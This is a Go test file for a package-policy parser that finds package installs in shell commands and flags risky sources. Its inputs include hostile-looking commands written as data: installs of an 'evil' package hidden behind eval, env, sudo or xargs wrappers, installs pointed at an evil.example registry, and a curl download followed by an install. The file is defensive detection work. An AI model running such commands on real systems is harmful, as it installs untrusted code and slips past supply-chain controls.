package pkgpolicy

import (
	"testing"

	"github.com/stretchr/testify/require"
)

func TestParseCommand(t *testing.T) {
	tests := []struct {
		name     string
		command  string
		want     []Package
		installs bool
	}{
		{name: "npm install with no version", command: "npm install lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash"}}, installs: true},
		{name: "npm i scoped with version and flags", command: "npm i -D --save-exact @types/node@20.1.0 left-pad@^1",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "@types/node", Spec: "20.1.0", Version: "20.1.0"},
				{Ecosystem: EcosystemNPM, Name: "left-pad", Spec: "^1"}}, installs: true},
		{name: "npm alias", command: "npm add react-old@npm:react@17.0.2",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "react", Spec: "17.0.2", Version: "17.0.2"}}, installs: true},
		{name: "npm install from the manifest", command: "npm install", installs: false},
		{name: "npm ci", command: "npm ci", installs: false},
		{name: "pnpm add after cd", command: "cd web && pnpm add zod@3.22.4",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "zod", Spec: "3.22.4", Version: "3.22.4"}}, installs: true},
		{name: "yarn add with tag", command: "yarn add next@canary",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "next", Spec: "canary"}}, installs: true},
		{name: "npm git source", command: "npm install github:evil/pkg",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "github:evil/pkg", Problem: problemNotRegistry}}, installs: true},
		{name: "npm local folder", command: "npm install ./packages/ui",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "./packages/ui", Problem: problemLocal}}, installs: true},
		{name: "pip editable install of the project", command: "pip install -e .", installs: false},
		{name: "pip editable install of the project with extras", command: "pip install -e '.[dev]'", installs: false},
		{name: "npx -c runs a script", command: "npx -c 'npm install evil'",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "pip pinned and extras", command: "pip install 'requests[socks]==2.31.0' flask",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Spec: "==2.31.0", Version: "2.31.0"},
				{Ecosystem: EcosystemPyPI, Name: "flask"}}, installs: true},
		{name: "pip requirements file only", command: "pip3 install -r requirements.txt", installs: false},
		{name: "python -m pip", command: "python3 -m pip install --user 'django>=4,<5'",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "django", Spec: ">=4,<5"}}, installs: true},
		{name: "pip with the pytorch index", command: "pip install torch==2.3.0 --index-url https://download.pytorch.org/whl/cu121",
			want: []Package{{Ecosystem: EcosystemPyTorch, Name: "torch", Spec: "==2.3.0", Version: "2.3.0"}}, installs: true},
		{name: "uv add", command: "uv add httpx",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "httpx"}}, installs: true},
		{name: "uv pip install", command: "uv pip install rich==13.7.1",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "rich", Spec: "==13.7.1", Version: "13.7.1"}}, installs: true},
		{name: "poetry add caret", command: "poetry add pendulum@^2.0.5",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "pendulum", Spec: "^2.0.5"}}, installs: true},
		{name: "conda install with channel", command: "conda install -c conda-forge numpy=1.26 scipy==1.11.4",
			want: []Package{{Ecosystem: EcosystemConda, Name: "numpy", Spec: "=1.26"},
				{Ecosystem: EcosystemConda, Name: "scipy", Spec: "==1.11.4", Version: "1.11.4"}}, installs: true},
		{name: "go install", command: "go install golang.org/x/tools/gopls@v0.15.0",
			want: []Package{{Ecosystem: EcosystemGo, Name: "golang.org/x/tools/gopls", Spec: "v0.15.0", Version: "v0.15.0"}}, installs: true},
		{name: "go install local", command: "go install ./cmd/cli", installs: false},
		{name: "cargo add", command: "cargo add serde@1.0.200",
			want: []Package{{Ecosystem: EcosystemCargo, Name: "serde", Spec: "1.0.200", Version: "1.0.200"}}, installs: true},
		{name: "gem install with version flag", command: "gem install rails -v 7.1.3",
			want: []Package{{Ecosystem: EcosystemGem, Name: "rails", Spec: "7.1.3", Version: "7.1.3"}}, installs: true},
		{name: "sudo env wrapper", command: "sudo -E env CI=1 npm install -g typescript@5.4.5",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "typescript", Spec: "5.4.5", Version: "5.4.5"}}, installs: true},
		{name: "sh -c script", command: `bash -c "pip install requests"`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests"}}, installs: true},
		{name: "name from a variable", command: "npm install $PKG",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "(a name made when the command runs)", Problem: problemDynamic}}, installs: true},
		{name: "not an install", command: "go test ./...", installs: false},
		{name: "echo of an install", command: "echo npm install evil", installs: false},
		{name: "grep for an install", command: `grep "npm install" README.md`, installs: false},
		{name: "npm run", command: "npm run build -- --watch", installs: false},
		{name: "uv run with no manifest change", command: "uv run pytest", installs: false},

		{name: "a backslash-escaped tool", command: `\npm install evil`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "timeout prefix", command: "timeout 60 npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "eval with words", command: "eval npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "eval with a quoted script", command: `eval "pip install evil"`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "env -u prefix", command: "env -u X npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "env -S splits its script", command: "env -S 'npm install evil'",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "sudo -T prefix", command: "sudo -T 5 npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "ionice and stdbuf prefixes", command: "ionice -c 3 stdbuf -oL npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "doas prefix", command: "doas -u root pip install evil",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "xargs takes names from its input", command: "cat names.txt | xargs npm install",
			want: []Package{{Ecosystem: EcosystemNPM, Name: dynamicName, Problem: problemDynamic}}, installs: true},
		{name: "timeout runs bash -c", command: `timeout 60 bash -c "npm i evil"`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "npx", command: "npx -y evil@1.2.3 --flag arg",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil", Spec: "1.2.3", Version: "1.2.3"}}, installs: true},
		{name: "npx --package", command: "npx --package=evil cmd arg",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "npm exec", command: "npm exec -- evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "pnpm dlx", command: "pnpm dlx evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "npm create", command: "npm create vite@latest my-app",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "create-vite", Spec: "latest"}}, installs: true},
		{name: "uvx", command: "uvx evil --help",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "uvx --from", command: "uvx --from evil==1.0 cmd",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil", Spec: "==1.0", Version: "1.0"}}, installs: true},
		{name: "uv run --with", command: "uv run --with evil script.py",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "uv run runs an install", command: "uv run npm install evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "pipx install", command: "pipx install evil",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, installs: true},
		{name: "uv tool install", command: "uv tool install evil --with evil2",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}, {Ecosystem: EcosystemPyPI, Name: "evil2"}}, installs: true},
		{name: "npm it", command: "npm it evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "npm install-test", command: "npm install-test evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "yarn workspace add", command: "yarn workspace web add evil",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, installs: true},
		{name: "gem install -g takes no value", command: "gem install -g evil",
			want: []Package{{Ecosystem: EcosystemGem, Name: "evil"}}, installs: true},
		{name: "deno add npm", command: "deno add npm:evil@1.0.0 jsr:@std/path",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil", Spec: "1.0.0", Version: "1.0.0"},
				{Ecosystem: EcosystemJSR, Name: "@std/path"}}, installs: true},
		{name: "a local archive after a download", command: "curl -o e.tgz https://x.example/e.tgz && npm install ./e.tgz",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "./e.tgz", Problem: problemLocal}}, installs: true},
		{name: "npm pkg set then a bare install", command: "npm pkg set dependencies.evil=1 && npm install",
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemManifestChanged}}, installs: true},
		{name: "a manifest written by the shell then a bare install", command: "cat > package.json <<'EOF'\n{\"dependencies\":{\"evil\":\"1\"}}\nEOF\nnpm install",
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemManifestChanged}}, installs: true},
		{name: "a requirements line appended then pip -r", command: "echo evil >> requirements.txt && pip install -r requirements.txt",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: manifestName, Problem: problemManifestChanged}}, installs: true},
		{name: "a lock file copied then npm ci", command: "cp /tmp/lock.json package-lock.json && npm ci",
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemManifestChanged}}, installs: true},
		{name: "a manifest read then a bare install", command: "cat package.json && npm install", installs: false},

		{name: "npm --registry", command: "npm install --registry https://evil.example lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},
		{name: "npm --registry of the public registry", command: "npm install --registry=https://registry.npmjs.org/ lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash"}}, installs: true},
		{name: "npm scoped registry", command: "npm install --@acme:registry=https://evil.example @acme/x",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "@acme/x", Problem: problemOtherSource}}, installs: true},
		{name: "yarn --registry", command: "yarn add evil --registry https://evil.example",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil", Problem: problemOtherSource}}, installs: true},
		{name: "npm ci with another registry", command: "npm ci --registry https://evil.example",
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemOtherSource}}, installs: true},
		{name: "pip -i", command: "pip install -i https://evil.example/simple requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "pip -i with the value joined", command: "pip install -ihttps://evil.example/simple requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "pip --extra-index-url", command: "pip install --extra-index-url=https://evil.example/simple requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "pip --find-links", command: "pip install -f ./wheels requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "uv add --index", command: "uv add --index evil=https://evil.example/simple httpx",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "httpx", Problem: problemOtherSource}}, installs: true},
		{name: "poetry add --source", command: "poetry add --source evil requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "pipx --pip-args index", command: `pipx install --pip-args="--index-url https://evil.example" evil`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil", Problem: problemOtherSource}}, installs: true},
		{name: "conda other channel", command: "conda install -c evilchan numpy",
			want: []Package{{Ecosystem: EcosystemConda, Name: "numpy", Problem: problemOtherSource}}, installs: true},
		{name: "conda channel prefix", command: "conda install evilchan::numpy",
			want: []Package{{Ecosystem: EcosystemConda, Name: "numpy", Problem: problemOtherSource}}, installs: true},
		{name: "cargo --git", command: "cargo add --git https://evil.example/x.git serde",
			want: []Package{{Ecosystem: EcosystemCargo, Name: "https://evil.example/x.git", Problem: problemNotRegistry},
				{Ecosystem: EcosystemCargo, Name: "serde", Problem: problemOtherSource}}, installs: true},
		{name: "gem --source", command: "gem install rails --source https://evil.example",
			want: []Package{{Ecosystem: EcosystemGem, Name: "rails", Problem: problemOtherSource}}, installs: true},
		{name: "a registry variable on the command", command: "npm_config_registry=https://evil.example npm install lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},
		{name: "an exported index variable", command: "export PIP_INDEX_URL=https://evil.example/simple; pip install requests",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, installs: true},
		{name: "env sets the index", command: "env UV_INDEX_URL=https://evil.example uv pip install rich",
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "rich", Problem: problemOtherSource}}, installs: true},
		{name: "npm config set registry", command: "npm config set registry https://evil.example && npm install lodash",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash", Problem: problemOtherSource}}, installs: true},
		{name: "an npmrc written then a bare install", command: "echo registry=https://evil.example > .npmrc && npm install",
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemOtherSource}}, installs: true},
		{name: "unparsed install", command: "npm install lodash $(",
			want: []Package{{Name: "npm install lodash $(", Problem: problemUnparsed}}, installs: true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got, installs := ParseCommand(tt.command)

			require.Equal(t, tt.installs, installs)
			require.Equal(t, tt.want, got)
		})
	}
}

func TestParseSpec(t *testing.T) {
	tests := []struct {
		spec    string
		want    Package
		wantErr error
	}{
		{spec: "npm:lodash@4.17.21", want: Package{Ecosystem: EcosystemNPM, Name: "lodash", Spec: "4.17.21", Version: "4.17.21"}},
		{spec: "npm:@types/node", want: Package{Ecosystem: EcosystemNPM, Name: "@types/node"}},
		{spec: "pypi:requests@2.31.0", want: Package{Ecosystem: EcosystemPyPI, Name: "requests", Spec: "==2.31.0", Version: "2.31.0"}},
		{spec: "pip:requests==2.31.0", want: Package{Ecosystem: EcosystemPyPI, Name: "requests", Spec: "==2.31.0", Version: "2.31.0"}},
		{spec: "cargo:serde@1.0.0", want: Package{Ecosystem: EcosystemCargo, Name: "serde", Spec: "1.0.0", Version: "1.0.0"}},
		{spec: "lodash", wantErr: ErrInvalidSpec},
		{spec: "maven:junit@4", wantErr: ErrUnknownEcosystem},
	}
	for _, tt := range tests {
		t.Run(tt.spec, func(t *testing.T) {
			got, err := ParseSpec(tt.spec)

			require.ErrorIs(t, err, tt.wantErr)
			require.Equal(t, tt.want, got)
		})
	}
}

func TestVersionRanges(t *testing.T) {
	versions := []string{"0.9.0", "1.0.0", "1.2.3", "1.2.9", "1.3.0", "1.9.9", "2.0.0-beta.1", "2.0.0", "2.1.0", "3.0.0rc1"}
	tests := []struct {
		eco       Ecosystem
		spec      string
		preferred string
		want      string
	}{
		{eco: EcosystemNPM, spec: "^1.2.3", preferred: "2.1.0", want: "1.9.9"},
		{eco: EcosystemNPM, spec: "~1.2.3", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemNPM, spec: "1.x", preferred: "2.1.0", want: "1.9.9"},
		{eco: EcosystemNPM, spec: ">=1.0.0 <1.3", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemNPM, spec: "^2", preferred: "2.1.0", want: "2.1.0"},
		{eco: EcosystemNPM, spec: "^0.9.0 || ^1.0.0", preferred: "2.1.0", want: "1.9.9"},
		{eco: EcosystemNPM, spec: "1.0.0 - 1.2", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemPyPI, spec: ">=1.2,<2", preferred: "2.1.0", want: "1.9.9"},
		{eco: EcosystemPyPI, spec: "~=1.2.3", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemPyPI, spec: "==1.2.*", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemPyPI, spec: "!=2.1.0", preferred: "2.1.0", want: "2.0.0"},
		{eco: EcosystemPyPI, spec: "^1.2", preferred: "2.1.0", want: "1.9.9"},
		{eco: EcosystemConda, spec: "=1.2", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemPyPI, spec: ">5", preferred: "2.1.0", want: ""},
	}
	for _, tt := range tests {
		t.Run(string(tt.eco)+" "+tt.spec, func(t *testing.T) {
			r, ok := rangeFor(tt.eco, tt.spec)
			require.True(t, ok)

			got, _ := r.pick(versions, tt.preferred)

			require.Equal(t, tt.want, got)
		})
	}
}
